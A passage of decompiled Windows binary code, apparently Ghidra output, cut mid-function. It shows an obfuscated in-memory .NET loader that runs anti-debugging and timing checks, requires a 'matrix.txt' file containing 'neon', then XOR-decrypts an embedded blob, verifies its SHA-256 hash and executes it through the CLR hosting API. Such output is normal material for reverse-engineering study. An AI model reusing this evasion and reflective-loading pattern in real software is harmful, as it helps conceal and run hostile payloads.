        pcVar4 = (char *)0x0;
        cVar1 = local_128;
        if (local_128 == '\0') {
LAB_140002cff:
          pcVar5 = &local_128;
        }
        else {
          do {
            if ((cVar1 == '\\') || (cVar1 == '/')) {
              pcVar4 = pcVar5;
            }
            pcVar6 = pcVar5 + 1;
            pcVar5 = pcVar5 + 1;
            cVar1 = *pcVar6;
          } while (*pcVar6 != '\0');
          pcVar5 = pcVar4 + 1;
          if (pcVar4 == (char *)0x0) goto LAB_140002cff;
        }
        uVar7 = DAT_14004bad4 ^ 0x91;
      }
      else if (uVar7 == 0x34) {
        uVar7 = DAT_14004bad4 ^ 0xa3;
        local_138[0] = CONCAT17(local_138[0]._7_1_,0x797469636874);
      }
      else if (uVar7 == 0x69) {
        pcVar4 = &local_128;
        pcVar6 = (char *)0x0;
        cVar1 = local_128;
        if (local_128 != '\0') {
          do {
            if ((cVar1 == '\\') || (cVar1 == '/')) {
              pcVar6 = pcVar4;
            }
            cVar1 = pcVar4[1];
            pcVar4 = pcVar4 + 1;
          } while (cVar1 != '\0');
          if (pcVar6 != (char *)0x0) {
            *pcVar6 = '\0';
          }
        }
        uVar7 = DAT_14004bad4 ^ 0xb1;
      }
      else {
        if (uVar7 != 0xe7) goto LAB_140002d63;
        GetModuleFileNameA((HMODULE)0x0,&local_128,0x104);
        uVar7 = DAT_14004bad4 ^ 0xcc;
      }
      FUN_1400011f0();
    } while (uVar7 != 0x55);
  }
  return uVar8;
}


// Function: FUN_140002dc0

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

ulonglong FUN_140002dc0(void)

{
  code *pcVar1;
  byte bVar2;
  longlong lVar3;
  ulonglong uVar4;
  int iVar5;
  uint uVar6;
  byte *pbVar7;
  byte *pbVar8;
  uint uVar9;
  uint uVar10;
  HANDLE hFile;
  byte bVar11;
  bool bVar12;
  undefined1 auStackY_2f8 [32];
  byte local_2b0 [8];
  byte local_2a8 [8];
  undefined4 local_2a0;
  DWORD local_298 [4];
  byte local_288 [65];
  byte local_247 [271];
  byte local_138 [272];
  ulonglong local_28;
  
  local_28 = DAT_14004b040 ^ (ulonglong)auStackY_2f8;
  uVar9 = DAT_14004bad4 ^ 0x21;
  FUN_14001d600((undefined1 (*) [32])(local_288 + 0x40),0,0x104);
  local_2a8[0] = 0;
  local_2a8[1] = 0;
  local_2a8[2] = 0;
  local_2a8[3] = 0;
  local_2a8[4] = 0;
  local_2a8[5] = 0;
  local_2a8[6] = 0;
  local_2a8[7] = 0;
  local_2a0 = 0;
  FUN_14001d600((undefined1 (*) [32])local_138,0,0x104);
  local_2b0[0] = 0;
  local_2b0[1] = 0;
  local_2b0[2] = 0;
  local_2b0[3] = 0;
  uVar10 = 0;
  local_2b0[4] = 0;
  uVar4 = 0;
  local_298[0] = 0;
  hFile = (HANDLE)0xffffffffffffffff;
  local_288[0] = 0;
  local_288[1] = 0;
  local_288[2] = 0;
  local_288[3] = 0;
  local_288[4] = 0;
  local_288[5] = 0;
  local_288[6] = 0;
  local_288[7] = 0;
  local_288[8] = 0;
  local_288[9] = 0;
  local_288[10] = 0;
  local_288[0xb] = 0;
  local_288[0xc] = 0;
  local_288[0xd] = 0;
  local_288[0xe] = 0;
  local_288[0xf] = 0;
  local_288[0x10] = 0;
  local_288[0x11] = 0;
  local_288[0x12] = 0;
  local_288[0x13] = 0;
  local_288[0x14] = 0;
  local_288[0x15] = 0;
  local_288[0x16] = 0;
  local_288[0x17] = 0;
  local_288[0x18] = 0;
  local_288[0x19] = 0;
  local_288[0x1a] = 0;
  local_288[0x1b] = 0;
  local_288[0x1c] = 0;
  local_288[0x1d] = 0;
  local_288[0x1e] = 0;
  local_288[0x1f] = 0;
  local_288[0x20] = 0;
  local_288[0x21] = 0;
  local_288[0x22] = 0;
  local_288[0x23] = 0;
  local_288[0x24] = 0;
  local_288[0x25] = 0;
  local_288[0x26] = 0;
  local_288[0x27] = 0;
  local_288[0x28] = 0;
  local_288[0x29] = 0;
  local_288[0x2a] = 0;
  local_288[0x2b] = 0;
  local_288[0x2c] = 0;
  local_288[0x2d] = 0;
  local_288[0x2e] = 0;
  local_288[0x2f] = 0;
  local_288[0x30] = 0;
  local_288[0x31] = 0;
  local_288[0x32] = 0;
  local_288[0x33] = 0;
  local_288[0x34] = 0;
  local_288[0x35] = 0;
  local_288[0x36] = 0;
  local_288[0x37] = 0;
  local_288[0x38] = 0;
  local_288[0x39] = 0;
  local_288[0x3a] = 0;
  local_288[0x3b] = 0;
  local_288[0x3c] = 0;
  local_288[0x3d] = 0;
  local_288[0x3e] = 0;
  local_288[0x3f] = 0;
  if (uVar9 != (DAT_14004bad4 ^ 0xf0)) {
    bVar11 = local_2a8[0];
    do {
      if (uVar9 == (DAT_14004bad4 ^ 0xf)) {
        return uVar4;
      }
      if ((((char)DAT_14004bae4 * ((char)DAT_14004bae4 + -1) & 1U) == 0) &&
         (ProcessEnvironmentBlock != (void *)0x0)) {
        DAT_14004bad8 =
             (*(uint *)((longlong)ProcessEnvironmentBlock + 0xbc) | DAT_14004bad8) -
             (*(uint *)((longlong)ProcessEnvironmentBlock + 0xbc) & DAT_14004bad8);
      }
      DAT_14004bad8 = (uVar9 * 0xc7e1 | DAT_14004bad8) - (uVar9 * 0xc7e1 & DAT_14004bad8);
      switch(uVar9) {
      case 0x1b:
        bVar12 = uVar10 == 4;
        uVar4 = (ulonglong)bVar12;
        if (bVar12) {
          lVar3 = 0;
          do {
            if ((local_288[lVar3] | 0x20) != local_2b0[lVar3]) {
              uVar4 = 0;
              goto LAB_14000315a;
            }
            lVar3 = lVar3 + 1;
          } while (lVar3 < 4);
        }
        if (bVar12) {
          uVar9 = DAT_14004bad4 ^ 0xf0;
        }
        else {
LAB_14000315a:
          uVar9 = DAT_14004bad4 ^ 0xf;
        }
        break;
      default:
LAB_14000316b:
        uVar9 = DAT_14004bad4 ^ 0xf;
        uVar4 = 0;
        break;
      case 0x26:
        iVar5 = 0;
        lVar3 = 0;
        bVar2 = local_288[0x40];
        while (bVar2 != 0) {
          local_138[lVar3] = bVar2;
          iVar5 = iVar5 + 1;
          pbVar7 = local_247 + lVar3;
          lVar3 = lVar3 + 1;
          bVar2 = *pbVar7;
        }
        local_138[lVar3] = 0x5c;
        uVar9 = iVar5 + 1;
        lVar3 = lVar3 + 1;
        if (bVar11 != 0) {
          pbVar7 = local_2a8;
          bVar2 = bVar11;
          do {
            local_138[lVar3] = bVar2;
            pbVar7 = pbVar7 + 1;
            bVar2 = *pbVar7;
            uVar9 = uVar9 + 1;
            lVar3 = lVar3 + 1;
          } while (bVar2 != 0);
        }
        if (0x103 < uVar9) {
LAB_140003223:
          FUN_140004cd8();
          pcVar1 = (code *)swi(3);
          uVar4 = (*pcVar1)();
          return uVar4;
        }
        local_138[lVar3] = 0;
        hFile = CreateFileA((LPCSTR)local_138,0x80000000,1,(LPSECURITY_ATTRIBUTES)0x0,3,0x80,
                            (HANDLE)0x0);
        if (hFile == (HANDLE)0xffffffffffffffff) goto LAB_14000316b;
        uVar9 = DAT_14004bad4 ^ 0xe7;
        break;
      case 0x42:
        ReadFile(hFile,local_288,0x3f,local_298,(LPOVERLAPPED)0x0);
        CloseHandle(hFile);
        uVar9 = DAT_14004bad4 ^ 0x14;
        uVar10 = local_298[0];
        break;
      case 0x84:
        GetModuleFileNameA((HMODULE)0x0,(LPSTR)(local_288 + 0x40),0x104);
        pbVar7 = local_288 + 0x40;
        pbVar8 = (byte *)0x0;
        bVar2 = local_288[0x40];
        if (local_288[0x40] != 0) {
          do {
            if ((bVar2 == 0x5c) || (bVar2 == 0x2f)) {
              pbVar8 = pbVar7;
            }
            bVar2 = pbVar7[1];
            pbVar7 = pbVar7 + 1;
          } while (bVar2 != 0);
          if (pbVar8 != (byte *)0x0) {
            *pbVar8 = 0;
          }
        }
        uVar9 = DAT_14004bad4 ^ 0x59;
        break;
      case 0xb1:
        if (0 < (int)uVar10) {
          pbVar7 = local_288 + (int)uVar10;
          do {
            pbVar8 = pbVar7 + -1;
            pbVar7 = pbVar7 + -1;
            if (' ' < (char)*pbVar8) break;
            uVar10 = uVar10 - 1;
            if (0x3f < uVar10) goto LAB_140003223;
            *pbVar7 = 0;
          } while (0 < (int)uVar10);
        }
        uVar9 = DAT_14004bad4 ^ 0xbe;
        local_2b0[0] = 0x6e;
        local_2b0[1] = 0x65;
        local_2b0[2] = 0x6f;
        local_2b0[3] = 0x6e;
        local_2b0[4] = 0;
        break;
      case 0xfc:
        bVar11 = 0x6d;
        uVar9 = DAT_14004bad4 ^ 0x83;
        local_2a8[0] = 0x6d;
        local_2a8[1] = 0x61;
        local_2a8[2] = 0x74;
        local_2a8[3] = 0x72;
        local_2a8[4] = 0x69;
        local_2a8[5] = 0x78;
        local_2a8[6] = 0x2e;
        local_2a8[7] = 0x74;
        local_2a0 = CONCAT13(local_2a0._3_1_,0x7478);
      }
      if ((ProcessEnvironmentBlock != (void *)0x0) &&
         (lVar3 = *(longlong *)((longlong)ProcessEnvironmentBlock + 0x30), lVar3 != 0)) {
        uVar6 = *(uint *)(lVar3 + 0x74) ^ *(uint *)(lVar3 + 0x70);
        DAT_14004bad0 = (uVar6 | DAT_14004bad0) - (uVar6 & DAT_14004bad0);
      }
    } while (uVar9 != (DAT_14004bad4 ^ 0xf0));
  }
  return uVar4;
}


// Function: FUN_140003330

undefined8 * FUN_140003330(undefined8 *param_1,longlong *param_2)

{
  code *pcVar1;
  longlong *plVar2;
  int iVar3;
  longlong lVar4;
  longlong *local_res10;
  longlong *local_res18 [2];
  
  local_res10 = (longlong *)0x0;
  local_res18[0] = (longlong *)0x0;
  if (param_2 == (longlong *)0x0) {
LAB_1400033f5:
    *param_1 = 0;
    if (local_res18[0] != (longlong *)0x0) {
      (**(code **)(*local_res18[0] + 0x10))(local_res18[0]);
    }
  }
  else {
    local_res10 = (longlong *)0x0;
    iVar3 = (**(code **)(*param_2 + 0x68))(param_2,&local_res10);
    plVar2 = local_res10;
    if (iVar3 < 0) goto LAB_1400033f5;
    if (local_res10 == (longlong *)0x0) {
LAB_1400033c6:
      *param_1 = 0;
      if (local_res18[0] != (longlong *)0x0) {
        (**(code **)(*local_res18[0] + 0x10))();
      }
      if (local_res10 == (longlong *)0x0) {
        return param_1;
      }
      lVar4 = *local_res10;
      goto LAB_140003416;
    }
    pcVar1 = *(code **)*local_res10;
    if (local_res18[0] != (longlong *)0x0) {
      (**(code **)(*local_res18[0] + 0x10))();
    }
    local_res18[0] = (longlong *)0x0;
    iVar3 = (*pcVar1)(plVar2,&DAT_1400470b8,local_res18);
    if (iVar3 < 0) goto LAB_1400033c6;
    *param_1 = local_res18[0];
    local_res18[0] = (longlong *)0x0;
  }
  if (local_res10 == (longlong *)0x0) {
    return param_1;
  }
  lVar4 = *local_res10;
LAB_140003416:
  (**(code **)(lVar4 + 0x10))(local_res10);
  return param_1;
}


// Function: FUN_140003430

undefined8 * FUN_140003430(undefined8 *param_1,longlong *param_2,longlong param_3)

{
  longlong *plVar1;
  int iVar2;
  longlong *local_res20;
  
  local_res20 = (longlong *)0x0;
  plVar1 = (longlong *)*param_2;
  if ((plVar1 != (longlong *)0x0) && (param_3 != 0)) {
    local_res20 = (longlong *)0x0;
    iVar2 = (**(code **)(*plVar1 + 0x168))(plVar1,param_3,&local_res20);
    if (-1 < iVar2) {
      *param_1 = local_res20;
      local_res20 = (longlong *)0x0;
      goto LAB_1400034a3;
    }
  }
  *param_1 = 0;
  if (local_res20 != (longlong *)0x0) {
    (**(code **)(*local_res20 + 0x10))();
  }
LAB_1400034a3:
  if ((longlong *)*param_2 != (longlong *)0x0) {
    (**(code **)(*(longlong *)*param_2 + 0x10))();
  }
  return param_1;
}


// Function: FUN_1400034d0

undefined8 * FUN_1400034d0(undefined8 *param_1,longlong *param_2)

{
  longlong *plVar1;
  int iVar2;
  longlong *local_res18;
  
  local_res18 = (longlong *)0x0;
  plVar1 = (longlong *)*param_2;
  if (plVar1 != (longlong *)0x0) {
    local_res18 = (longlong *)0x0;
    iVar2 = (**(code **)(*plVar1 + 0x80))(plVar1,&local_res18);
    if (-1 < iVar2) {
      *param_1 = local_res18;
      local_res18 = (longlong *)0x0;
      goto LAB_140003538;
    }
  }
  *param_1 = 0;
  if (local_res18 != (longlong *)0x0) {
    (**(code **)(*local_res18 + 0x10))();
  }
LAB_140003538:
  if ((longlong *)*param_2 != (longlong *)0x0) {
    (**(code **)(*(longlong *)*param_2 + 0x10))();
  }
  return param_1;
}


// Function: FUN_140003560

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

void FUN_140003560(void)

{
  int iVar1;
  HRESULT HVar2;
  undefined8 *puVar3;
  SAFEARRAY *pSVar4;
  longlong *plVar5;
  SAFEARRAY *pSVar6;
  SAFEARRAY *pSVar7;
  SAFEARRAY *pSVar8;
  SAFEARRAY *pSVar9;
  SAFEARRAY *pSVar10;
  SAFEARRAY *pSVar11;
  SAFEARRAY *pSVar12;
  SAFEARRAY *pSVar13;
  undefined1 auStack_138 [32];
  SAFEARRAY *local_118;
  LONG local_110;
  undefined4 uStack_10c;
  int local_108 [2];
  longlong *local_100;
  longlong *local_f8;
  SAFEARRAY *local_f0;
  SAFEARRAY *local_e8;
  SAFEARRAYBOUND local_e0;
  SAFEARRAY *local_d8;
  SAFEARRAY *local_d0;
  SAFEARRAY *local_c8;
  _union_2707 local_c0;
  _union_2707 local_a8;
  undefined4 local_88;
  ULONG UStack_84;
  undefined4 uStack_80;
  undefined4 uStack_7c;
  undefined8 local_78;
  VARIANTARG local_68;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined2 local_3c;
  ulonglong local_30;
  
  local_30 = DAT_14004b040 ^ (ulonglong)auStack_138;
  pSVar9 = (SAFEARRAY *)0x0;
  pSVar12 = (SAFEARRAY *)0x0;
  local_d8 = (SAFEARRAY *)0x0;
  pSVar7 = (SAFEARRAY *)0x0;
  local_d0 = (SAFEARRAY *)0x0;
  pSVar10 = (SAFEARRAY *)0x0;
  local_c8 = (SAFEARRAY *)0x0;
  local_e8 = (SAFEARRAY *)0x0;
  iVar1 = CLRCreateInstance(&DAT_1400470e8,&DAT_1400470d8,&local_e8);
  pSVar4 = local_e8;
  pSVar8 = pSVar9;
  pSVar11 = pSVar9;
  pSVar6 = pSVar9;
  pSVar13 = pSVar9;
  if (-1 < iVar1) {
    if (local_e8 == (SAFEARRAY *)0x0) goto LAB_140003926;
    local_f8 = (longlong *)0x0;
    local_50 = 0x340076;
    local_4c = 0x30002e;
    local_48 = 0x33002e;
    local_44 = 0x330030;
    local_40 = 0x390031;
    local_3c = 0;
    iVar1 = (**(code **)(*(longlong *)local_e8 + 0x18))(local_e8,&local_50,&DAT_1400470f8,&local_f8)
    ;
    pSVar8 = pSVar7;
    pSVar11 = pSVar10;
    pSVar6 = pSVar12;
    pSVar13 = pSVar4;
    if (-1 < iVar1) {
      local_108[0] = 0;
      iVar1 = (**(code **)(*local_f8 + 0x50))(local_f8,local_108);
      plVar5 = local_f8;
      if ((iVar1 < 0) || (local_108[0] == 0)) {
        plVar5 = (longlong *)0x0;
      }
      else {
        if (local_f8 == (longlong *)0x0) goto LAB_140003916;
        local_f0 = (SAFEARRAY *)0x0;
        iVar1 = (**(code **)(*local_f8 + 0x48))(local_f8,&DAT_1400470c8,&DAT_140047058,&local_f0);
        pSVar8 = pSVar9;
        pSVar11 = pSVar9;
        pSVar12 = pSVar9;
        if (-1 < iVar1) {
          iVar1 = (**(code **)(*(longlong *)local_f0 + 0x50))();
          pSVar4 = local_f0;
          pSVar6 = pSVar9;
          if (-1 < iVar1) {
            if (local_f0 == (SAFEARRAY *)0x0) goto LAB_14000390b;
            puVar3 = FUN_140003330(&local_100,(longlong *)local_f0);
            pSVar8 = (SAFEARRAY *)*puVar3;
            if (pSVar8 != (SAFEARRAY *)0x0) {
              *puVar3 = 0;
              pSVar12 = pSVar8;
              local_d8 = pSVar8;
            }
            if (local_100 != (longlong *)0x0) {
              (**(code **)(*local_100 + 0x10))();
            }
            pSVar6 = pSVar4;
            pSVar8 = pSVar7;
            pSVar11 = pSVar10;
            if (pSVar12 != (SAFEARRAY *)0x0) {
              local_e0.cElements = DAT_14004cc70;
              local_e0.lLbound = 0;
              pSVar4 = SafeArrayCreate(0x11,1,&local_e0);
              pSVar8 = pSVar9;
              pSVar11 = pSVar9;
              if (pSVar4 != (SAFEARRAY *)0x0) {
                local_100 = (longlong *)0x0;
                HVar2 = SafeArrayAccessData(pSVar4,&local_100);
                if (HVar2 < 0) {
                  pSVar4 = (SAFEARRAY *)0x0;
                  pSVar8 = pSVar7;
                  pSVar11 = pSVar10;
                }
                else {
                  FUN_14001d9c0(local_100,DAT_14004cc30,CONCAT44(uRam000000014004cc74,DAT_14004cc70)
                               );
                  SafeArrayUnaccessData(pSVar4);
                  local_118 = pSVar12;
                  (**(code **)(*(longlong *)pSVar12 + 8))(pSVar12);
                  puVar3 = FUN_140003430((undefined8 *)&local_110,(longlong *)&local_118,
                                         (longlong)pSVar4);
                  pSVar11 = (SAFEARRAY *)*puVar3;
                  if (pSVar11 != (SAFEARRAY *)0x0) {
                    *puVar3 = 0;
                    pSVar8 = pSVar11;
                    local_d0 = pSVar11;
                  }
                  if ((longlong *)CONCAT44(uStack_10c,local_110) != (longlong *)0x0) {
                    (**(code **)(*(longlong *)CONCAT44(uStack_10c,local_110) + 0x10))();
                  }
                  pSVar11 = pSVar10;
                  if (pSVar8 != (SAFEARRAY *)0x0) {
                    local_118 = pSVar8;
                    (**(code **)(*(longlong *)pSVar8 + 8))(pSVar8);
                    puVar3 = FUN_1400034d0((undefined8 *)&local_110,(longlong *)&local_118);
                    pSVar7 = (SAFEARRAY *)*puVar3;
                    pSVar11 = pSVar9;
                    if (pSVar7 != (SAFEARRAY *)0x0) {
                      *puVar3 = 0;
                      pSVar11 = pSVar7;
                      local_c8 = pSVar7;
                    }
                    if ((longlong *)CONCAT44(uStack_10c,local_110) != (longlong *)0x0) {
                      (**(code **)(*(longlong *)CONCAT44(uStack_10c,local_110) + 0x10))();
                    }
                    if (pSVar11 != (SAFEARRAY *)0x0) {
                      local_118 = SafeArrayCreateVector(0xc,0,1);
                      VariantInit((VARIANTARG *)&local_c0.n2);
                      local_c0.n2.vt = 0x2008;
                      local_c0.decVal.u2 = (_union_1719)SafeArrayCreateVector(8,0,0);
                      local_110 = 0;
                      SafeArrayPutElement(local_118,&local_110,&local_c0);
                      VariantClear((VARIANTARG *)&local_c0.n2);
                      if (local_118 != (SAFEARRAY *)0x0) {
                        VariantInit((VARIANTARG *)&local_a8.n2);
                        VariantInit(&local_68);
                        local_a8.n2.vt = 1;
                        local_88 = local_a8._0_4_;
                        UStack_84 = local_a8.decVal.Hi32;
                        uStack_80 = local_a8._8_4_;
                        uStack_7c = local_a8._12_4_;
                        local_78 = local_a8._16_8_;
                        (**(code **)(*(longlong *)pSVar11 + 0x128))
                                  (pSVar11,&local_88,local_118,&local_68);
                        VariantClear(&local_68);
                        SafeArrayDestroy(local_118);
                      }
                    }
                  }
                }
              }
              if (pSVar4 != (SAFEARRAY *)0x0) {
                SafeArrayDestroy(pSVar4);
              }
            }
          }
          if (pSVar6 != (SAFEARRAY *)0x0) {
            (**(code **)(*(longlong *)pSVar6 + 0x10))(pSVar6);
          }
        }
      }
LAB_14000390b:
      pSVar6 = pSVar12;
      if (plVar5 != (longlong *)0x0) {
        (**(code **)(*plVar5 + 0x10))();
      }
    }
  }
LAB_140003916:
  pSVar9 = pSVar8;
  if (pSVar13 != (SAFEARRAY *)0x0) {
    (**(code **)(*(longlong *)pSVar13 + 0x10))(pSVar13);
  }
LAB_140003926:
  if (pSVar11 != (SAFEARRAY *)0x0) {
    (**(code **)(*(longlong *)pSVar11 + 0x10))(pSVar11);
  }
  if (pSVar9 != (SAFEARRAY *)0x0) {
    (**(code **)(*(longlong *)pSVar9 + 0x10))(pSVar9);
  }
  if (pSVar6 != (SAFEARRAY *)0x0) {
    (**(code **)(*(longlong *)pSVar6 + 0x10))(pSVar6);
  }
  return;
}


// Function: FUN_140003980

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_140003980(void)

{
  uint *puVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined1 auVar4 [16];
  undefined8 uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  DWORD DVar10;
  uint *lpAddress;
  LARGE_INTEGER *pLVar11;
  ulonglong uVar12;
  uint uVar13;
  ulonglong uVar14;
  uint uVar15;
  uint uVar16;
  ulonglong uVar17;
  ulonglong uVar18;
  longlong lVar19;
  uint *puVar20;
  undefined1 auStack_108 [32];
  uint local_e8;
  uint local_e4;
  LARGE_INTEGER local_e0;
  char local_d8;
  LARGE_INTEGER local_c8;
  undefined8 uStack_c0;
  uint local_b8 [10];
  undefined8 local_90 [8];
  uint local_50;
  LARGE_INTEGER local_48;
  undefined8 uStack_40;
  LARGE_INTEGER local_38;
  undefined8 uStack_30;
  ulonglong local_28;
  
  local_28 = DAT_14004b040 ^ (ulonglong)auStack_108;
  if ((((DAT_14004bae4 & 0xff) * (uint)(byte)((char)DAT_14004bae4 - 1) & 1) == 0) &&
     (ProcessEnvironmentBlock != (void *)0x0)) {
    local_d8 = *(char *)((longlong)ProcessEnvironmentBlock + 2);
    uVar15 = 0xbeef0002;
    if (local_d8 != '\0') {
      uVar15 = 0xdead0001;
    }
    DAT_14004badc = (uVar15 | DAT_14004badc) - (uVar15 & DAT_14004badc);
  }
  uVar14 = 0;
  if (DAT_14004cc5d == '\0') {
    uVar5 = rdtsc();
    local_e8 = (uint)uVar5;
    local_e4 = 0x5a5a5a5a;
    DAT_14004cc7c = (local_e8 | 0x5a5a5a5a) - (local_e8 & 0x5a5a5a5a);
    DVar10 = GetTickCount();
    lVar19 = 0x40;
    DAT_14004cc78 = (DVar10 | 0xa5a5a5a5) - (DVar10 & 0xa5a5a5a5);
    uVar18 = uVar14;
    uVar12 = uVar14;
    do {
      uVar16 = (uint)uVar12 ^ DAT_14004cc78;
      uVar12 = (ulonglong)((uint)uVar12 + 0x9e3779b9);
      uVar15 = (DAT_14004cc7c | *(uint *)((longlong)&CRYPT_SHACAL2_K + uVar18)) -
               (DAT_14004cc7c & *(uint *)((longlong)&CRYPT_SHACAL2_K + uVar18));
      *(uint *)((longlong)&DAT_14004cc80 + uVar18) = (uVar16 | uVar15) - (uVar16 & uVar15);
      lVar19 = lVar19 + -1;
      uVar18 = uVar18 + 4;
    } while (lVar19 != 0);
    DAT_14004cc5d = '\x01';
  }
  local_e8 = 0xe17e68f7;
  uVar18 = uVar14;
  do {
    *(char *)((longlong)&local_48 + uVar18) = (char)local_e8;
    local_e8 = local_e8 * 0x41c64e6d + 0x3039;
    uVar15 = (local_e8 | DAT_14004bad0) - (local_e8 & DAT_14004bad0);
    local_e4 = DAT_14004bad0;
    uVar18 = uVar18 + 1;
    DAT_14004bad0 = uVar15;
  } while ((longlong)uVar18 < 0x20);
  lpAddress = VirtualAlloc((LPVOID)0x0,0x1f400,0x3000,4);
  if (lpAddress != (uint *)0x0) {
    local_c8 = local_48;
    uStack_c0 = uStack_40;
    local_48 = local_38;
    uStack_40 = uStack_30;
    uVar18 = uVar14;
    puVar20 = lpAddress;
    do {
      puVar1 = (uint *)(((longlong)&DAT_140027b80 - (longlong)lpAddress) + (longlong)puVar20);
      uVar15 = puVar1[1];
      uVar16 = puVar1[2];
      uVar6 = puVar1[3];
      pLVar11 = &local_48;
      if ((uVar18 & 0x10) == 0) {
        pLVar11 = &local_c8;
      }
      uVar13 = (int)uVar18 + 0x10;
      uVar18 = (ulonglong)uVar13;
      uVar7 = *(uint *)((longlong)pLVar11 + 4);
      uVar8 = pLVar11[1].s.LowPart;
      uVar9 = *(uint *)((longlong)pLVar11 + 0xc);
      *puVar20 = (pLVar11->s).LowPart ^ *puVar1;
      puVar20[1] = uVar7 ^ uVar15;
      puVar20[2] = uVar8 ^ uVar16;
      puVar20[3] = uVar9 ^ uVar6;
      puVar20 = puVar20 + 4;
    } while (uVar13 < 0x1f400);
    FUN_1400011a0();
    FUN_1400011f0();
    QueryPerformanceFrequency(&local_48);
    QueryPerformanceCounter(&local_c8);
    local_e4 = DAT_14004bad0;
    uVar18 = uVar14;
    do {
      local_e8 = (uint)uVar18;
      uVar18 = (ulonglong)(local_e8 + 0x12345);
      local_e4 = (local_e8 | local_e4) - (local_e8 & local_e4);
    } while ((int)(local_e8 + 0x12345) < 0x2468a0);
    QueryPerformanceCounter(&local_e0);
    uVar12 = CONCAT44(local_e0.s.HighPart,local_e0.s.LowPart) - (longlong)local_c8;
    uVar18 = -uVar12;
    if (-1 < (longlong)uVar12) {
      uVar18 = uVar12;
    }
    auVar4._8_8_ = 0;
    auVar4._0_8_ = local_48.QuadPart;
    lVar19 = SUB168(ZEXT816(0x624dd2f1a9fbe77) * auVar4,8);
    if (((ulonglong)(local_48.QuadPart - lVar19) >> 1) + lVar19 >> 9 < uVar18) {
      DAT_14004badc = (DAT_14004badc | 0xf00dbabe) - (DAT_14004badc & 0xf00dbabe);
    }
    DAT_14004bad8 = ((uint)uVar18 | DAT_14004bad8) - ((uint)uVar18 & DAT_14004bad8);
    local_e0.s.LowPart = local_e4;
    local_e8 = DAT_14004bad0;
    uVar12 = 0x1f400;
    local_b8[0] = 0x6a09e667;
    local_b8[8] = 0x1f400;
    local_b8[9] = 0;
    local_b8[1] = 0xbb67ae85;
    local_b8[2] = 0x3c6ef372;
    local_b8[3] = 0xa54ff53a;
    local_b8[4] = 0x510e527f;
    local_b8[5] = 0x9b05688c;
    local_b8[6] = 0x1f83d9ab;
    local_b8[7] = 0x5be0cd19;
    local_50 = 0;
    uVar18 = uVar14;
    puVar20 = lpAddress;
    DAT_14004bad0 = (local_e4 | DAT_14004bad0) - (local_e4 & DAT_14004bad0);
    do {
      uVar17 = uVar12 & 0xffffffff;
      uVar15 = 0x40 - (int)uVar18;
      if (uVar15 <= uVar12) {
        uVar17 = (ulonglong)uVar15;
      }
      FUN_14001d9c0((undefined8 *)((longlong)local_90 + uVar18),(undefined8 *)puVar20,uVar17);
      puVar20 = (uint *)((longlong)puVar20 + uVar17);
      local_50 = local_50 + (int)uVar17;
      uVar12 = uVar12 - uVar17;
      uVar18 = (ulonglong)local_50;
      if (local_50 == 0x40) {
        FUN_1400014c0(local_b8,(longlong)local_90);
        local_50 = 0;
        uVar18 = uVar14;
      }
    } while (uVar12 != 0);
    FUN_140001970(local_b8,(undefined1 *)&local_48);
    uVar18 = uVar14;
    do {
      pbVar2 = (byte *)((longlong)&local_48 + uVar18);
      local_e8 = (uint)uVar14;
      pbVar3 = &DAT_140046fd8 + uVar18;
      uVar18 = uVar18 + 1;
      local_e0.s.LowPart = (DWORD)(*pbVar3 ^ *pbVar2);
      uVar15 = (local_e0.s.LowPart & local_e8) + (local_e0.s.LowPart ^ local_e8);
      uVar14 = (ulonglong)uVar15;
    } while ((longlong)uVar18 < 0x20);
    if (uVar15 != 0) {
      puVar20 = lpAddress;
      for (lVar19 = 0x1f400; lVar19 != 0; lVar19 = lVar19 + -1) {
        *(undefined1 *)puVar20 = 0;
        puVar20 = (uint *)((longlong)puVar20 + 1);
      }
      VirtualFree(lpAddress,0,0x8000);
                    /* WARNING: Subroutine does not return */
      ExitProcess(0);
    }
    if (((DAT_14004bae4 & 0xff) * (uint)(byte)((char)DAT_14004bae4 - 1) & 1) == 0) {
      FUN_1400010c0();
    }
    FUN_1400011f0();
    if (ProcessEnvironmentBlock != (void *)0x0) {
      local_e0.s.LowPart = *(uint *)((longlong)ProcessEnvironmentBlock + 0xbc);
      local_e8 = DAT_14004bad8;
      DAT_14004bad8 = (local_e0.s.LowPart | DAT_14004bad8) - (local_e0.s.LowPart & DAT_14004bad8);
    }
    _DAT_14004cc70 = 0x1f400;
    DAT_14004cc30 = lpAddress;
    FUN_140003560();
    puVar20 = lpAddress;
    for (lVar19 = 0x1f400; lVar19 != 0; lVar19 = lVar19 + -1) {
      *(undefined1 *)puVar20 = 0;
      puVar20 = (uint *)((longlong)puVar20 + 1);
    }
    VirtualFree(lpAddress,0,0x8000);
    DAT_14004cc30 = (uint *)0x0;
    _DAT_14004cc70 = 0;
  }
  return;
}


// Function: FUN_140003f80

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

undefined8
FUN_140003f80(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  char cVar1;
  bool bVar2;
  int iVar3;
  HWND hWnd;
  undefined8 uVar4;
  ulonglong uVar5;
  FILE *pFVar6;
  _iobuf *p_Var7;
  undefined7 extraout_var;
  char *pcVar8;
  longlong lVar9;
  char *pcVar10;
  undefined1 auStack_98 [32];
  _CONSOLE_SCREEN_BUFFER_INFO local_78;
  byte local_58 [64];
  ulonglong local_18;
  
  local_18 = DAT_14004b040 ^ (ulonglong)auStack_98;
  DAT_14004cc68 = GetStdHandle(0xfffffff5);
  hWnd = GetConsoleWindow();
  lVar9 = 3;
  if (hWnd != (HWND)0x0) {
    ShowWindow(hWnd,3);
  }
  SetConsoleOutputCP(0xfde9);
  GetConsoleScreenBufferInfo(DAT_14004cc68,&local_78);
  if (((char)DAT_14004bae4 * ((char)DAT_14004bae4 + -1) & 1U) == 0) {
    FUN_1400010c0();
  }
  FUN_1400011f0();
  if (((DAT_14004cd80 != 1) && (uVar4 = FUN_140002b10(), (int)uVar4 != 0)) &&
     (uVar5 = FUN_140002dc0(), (int)uVar5 != 0)) {
    DAT_14004cd80 = 1;
  }
  if (DAT_14004cd80 != 1) {
